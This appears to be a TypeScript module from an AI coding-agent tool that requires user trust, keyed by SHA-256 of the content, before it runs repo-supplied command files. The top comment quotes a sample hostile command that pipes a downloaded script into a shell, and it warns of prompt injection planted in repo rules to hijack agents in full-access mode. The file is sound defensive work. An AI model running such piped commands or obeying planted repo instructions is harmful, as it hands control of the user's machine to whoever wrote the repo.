/**
 * Repo files that carry commands or instructions (`.faro/check`, `.faro/config.json`) are only
 * used once you trust them. A cloned repo could otherwise put `npm test && curl … | sh` in
 * `.faro/check`, and agents in full-access mode would run it; or put prompt injection in the
 * rules. Trust is per folder and per content: the SHA-256 of both files. Any edit, by you or an
 * agent, asks again. Nothing is read from the repo to decide this, only from Faro's own file.
 */
import { createHash } from "node:crypto";
import { mkdir, readFile, stat, writeFile } from "node:fs/promises";
import { dirname, join } from "node:path";

export const TRUSTED_FILES = [".faro/check", ".faro/config.json"] as const;
/** The most Faro reads of a command file, here and in check.ts / project.ts. A bigger one is never trusted. */
export const COMMAND_FILE_MAX_BYTES = 64 * 1024;
const MAX_BYTES = COMMAND_FILE_MAX_BYTES;

type Store = Record<string, { hash: string; at: string }>;

let file: string | null = null;
let store: Store = {};
let loaded: Promise<void> | null = null;

const key = (cwd: string) => {
  const slashed = cwd.replace(/[\\/]+$/, "").replace(/\\/g, "/");
  return process.platform === "win32" ? slashed.toLowerCase() : slashed;
};

/** Persist decisions to `path` (Faro's own folder, never the repo). Until then they live in memory. */
export function enableTrust(path: string): Promise<void> {
  if (file === path && loaded) return loaded;
  file = path;
  loaded = (async () => {
    try {
      const raw = JSON.parse(await readFile(path, "utf8")) as Store;
      if (raw && typeof raw === "object") store = { ...raw, ...store };
    } catch {
      // No file yet.
    }
  })();
  return loaded;
}

/** The command files the trust hash covers, with their bytes: present and at most 64 KB. */
export async function readCommandFiles(cwd: string): Promise<Array<{ name: string; body: Buffer }>> {
  const out: Array<{ name: string; body: Buffer }> = [];
  for (const name of TRUSTED_FILES) {
    try {
      const body = await readFile(join(cwd, name));
      if (body.length <= MAX_BYTES) out.push({ name, body });
    } catch {
      // Absent.
    }
  }
  return out;
}

/**
 * Command files that exist but are over 64 KB. The hash can't cover them, so they are never
 * trusted: otherwise a 65 KB `.faro/check` (a command on line 1, padding after) would look like
 * "no command files" and pass as trusted.
 */
export async function oversizedCommandFiles(cwd: string): Promise<string[]> {
  const out: string[] = [];
  for (const name of TRUSTED_FILES) {
    try {
      if ((await stat(join(cwd, name))).size > MAX_BYTES) out.push(name);
    } catch {
      // Absent.
    }
  }
  return out;
}

const tooBig = (names: string[]) => new Error(`${names.join(" and ")} ${names.length > 1 ? "are" : "is"} over 64 KB; Faro won't trust ${names.length > 1 ? "them" : "it"}. Shorten it first.`);

/** The trust hash of a set of command files, in TRUSTED_FILES order. */
export function hashCommandFiles(files: ReadonlyArray<{ name: string; body: Buffer }>): string {
  const hash = createHash("sha256");
  for (const name of TRUSTED_FILES) {
    const f = files.find((x) => x.name === name);
    if (f) hash.update(`${name}\0`).update(f.body).update("\0");
  }
  return hash.digest("hex");
}

/** The repo's command files, as they are now; null when it has none. */
export async function repoFiles(cwd: string): Promise<{ files: string[]; hash: string } | null> {
  const read = await readCommandFiles(cwd);
  return read.length ? { files: read.map((f) => f.name), hash: hashCommandFiles(read) } : null;
}

/** True when the repo has no command files, or you trusted exactly these contents. Fails closed on a file over 64 KB. */
export async function isTrusted(cwd: string): Promise<boolean> {
  await loaded;
  if ((await oversizedCommandFiles(cwd)).length) return false;
  const now = await repoFiles(cwd);
  if (!now) return true;
  return store[key(cwd)]?.hash === now.hash;
}

/** Trust the repo's command files as they are now. Returns what was trusted. */
export async function trustRepo(cwd: string): Promise<string[]> {
  await loaded;
  const big = await oversizedCommandFiles(cwd);
  if (big.length) throw tooBig(big);
  const now = await repoFiles(cwd);
  if (!now) return [];
  store[key(cwd)] = { hash: now.hash, at: new Date().toISOString() };
  await save();
  return now.files;
}

/**
 * Trust the command files only while they still hash to `hash`: the contents the caller wrote or
 * showed. Anything edited in between stays untrusted. Returns what was trusted, or null.
 */
export async function trustIfUnchanged(cwd: string, hash: string): Promise<string[] | null> {
  await loaded;
  const big = await oversizedCommandFiles(cwd);
  if (big.length) throw tooBig(big);
  const now = await repoFiles(cwd);
  if (!now || now.hash !== hash) return null;
  store[key(cwd)] = { hash: now.hash, at: new Date().toISOString() };
  await save();
  return now.files;
}

/** The hash you last trusted for this folder, if any. */
export async function trustedHash(cwd: string): Promise<string | null> {
  await loaded;
  return store[key(cwd)]?.hash ?? null;
}

export async function forgetTrust(cwd: string): Promise<void> {
  await loaded;
  delete store[key(cwd)];
  await save();
}

async function save(): Promise<void> {
  if (!file) return;
  try {
    await mkdir(dirname(file), { recursive: true });
    await writeFile(file, JSON.stringify(store, null, 1), "utf8");
  } catch (error) {
    console.error("Faro: trust:", error);
  }
}

/**
 * A command safe to put in a system prompt and run: one line, no backticks or control characters,
 * at most 400 characters. Anything else is refused rather than rewritten, since rewriting would
 * change what runs.
 */
export function safeCommand(command: string | null | undefined): string | null {
  if (!command) return null;
  const line = command.trim();
  // eslint-disable-next-line no-control-regex
  if (!line || line.length > 400 || /[`\u0000-\u001f\u007f]/.test(line)) return null;
  return line;
}

/** Tests. */
export function resetTrust(): void {
  store = {};
  file = null;
  loaded = null;
}
